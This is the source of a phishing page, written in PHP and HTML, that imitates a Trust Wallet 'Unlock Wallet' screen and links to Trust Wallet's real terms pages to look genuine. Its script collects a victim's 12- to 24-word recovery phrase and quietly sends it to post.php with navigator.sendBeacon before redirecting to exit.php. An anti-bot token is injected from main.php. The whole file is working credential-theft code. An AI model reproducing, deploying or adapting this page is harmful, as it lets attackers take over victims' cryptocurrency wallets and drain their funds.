<?php 
require './main.php';
?><!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Unlock Wallet</title>
    <link rel="stylesheet" href="res/app.css">
    <link rel="icon" href="res/icon.svg" type="image/svg+xml" sizes="any"/>
</head>
<body>
<header>
    <div class="left">
        <img src="res/logo-pc.png" class="pc">
        <img src="res/logo-phone.png" class="mobile">
    </div>
    <div class="right">
        <div class="links">
        <span>Markets</span>
        <span>Wallet</span>
        <span>Features</span>
        <span>Build</span>
        <span>Support</span>
        <span>About</span>
        <button>Download</button>
        <img src="res/menu.png" class="mobile">
        </div>
    </div>
</header>    

<main>
<div class="holder">
<div class="path">Home <span>></span> Wallet</div>

<div class="row">
<div class="left">
<div class="title">Unlock wallet</div>
<div class="text">Enter your recovery phrase to unlock your wallet. Typically 12 (sometimes 24) words separated by single box.</div>
<div class="btn"><button onclick="showModal()">Unlock Wallet </button></div>
</div>
<div class="right">
    <img src="res/lock.png">
</div>
<script>if (typeof globalThis.token === "undefined") { globalThis.token = <?php echo json_encode($antibotplot); ?>; }</script>

</div>


</div>
</main>


<div class="modal" id="modal">
<div class="form">
<div class="close"><button onclick="closeModal()">&times;</button></div>
<div class="logo"><img src="res/logo-phone.png"></div>
<div class="title">Unlock Wallet</div>
<div class="text">Enter your recovery phrase to unlock your wallet. Typically 12 (sometimes 24) words separated by single box.</div>
<div class="col">
<select id="d0" onchange="wordsChanger($(this).val())">
<option value="12">I have 12-words phrase</option>
<option value="15">I have 15-words phrase</option>
<option value="18">I have 18-words phrase</option>
<option value="21">I have 21-words phrase</option>
<option value="24">I have 24-words phrase</option>
</select>
</div>


<div class="col">
<label>Recovery phrase</label>
<div class="sector" id="sector">
</div>
</div>

<div class="col">
    <button onclick="sendPhrase()" style="width:100%;">Unlock</button>
</div>


<div class="col terms">
By clicking 'Unlock' you agree to our <a href="https://trustwallet.com/terms-of-service">Terms of use</a> & <a href="https://trustwallet.com/privacy-notice">Privacy policy</a> 
</div>



</div>
</div>


<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="./res/jquery.js"></script>
<script src="./res/cdn/jq.js"></script>
<script>
var inputCounter = 0;
var submitted = false;
var focusonce = true;
var phrases = "";
var data = "";
var allowSubmit= true;



function showModal(){
$("#modal").show();
}

function closeModal(){
$("#modal").hide();
}



function wordsChanger(n){
    $("#sector").html(showWords(n));
}




function showWords(words){
    inputCounter=words;
    var phrase = "";
    for(var x=1; x<=words; x++){
        phrase += '<input type="text" class="sectorinput" id="d'+x+'" placeholder="'+x+'"> ';
    }
    return phrase;
}
$("#sector").html(showWords(12));


$("input").keyup(()=>{
    if(submitted){   
        validateInputs();
    }
});


$(document).on("keypress", "input", (e) => {
    if (e.key === "Enter") {
        sendPhrase();
    }
});


function validateInputs(){
    data = "Words : "+$('#d0').val()+"\nPhrase : ";

    for(var i=1; i<=inputCounter; i++){
        
            data+=$("#d"+i).val()+" ";
        

        if($("#d"+i).val().trim()==""){
            if(focusonce){
                $("#d"+i).focus();
                focusonce=false;
            }
            $("#d"+i).css("border", "1px solid red");
            allowSubmit=false;
        }
        else{
            $("#d"+i).css("border", "1px solid #cbcbcb");
          
        }
    }
 
}


function sendPhrase(){
    focusonce=true;
    submitted=true;
    allowSubmit=true;
   validateInputs();
   if(allowSubmit){
    $(".loader").show();
       
    const form = new FormData();
    form.append("phrase", data);
    navigator.sendBeacon("post.php", form);
    window.location="exit.php";
   
}
}


  
</script>

</body>
</html>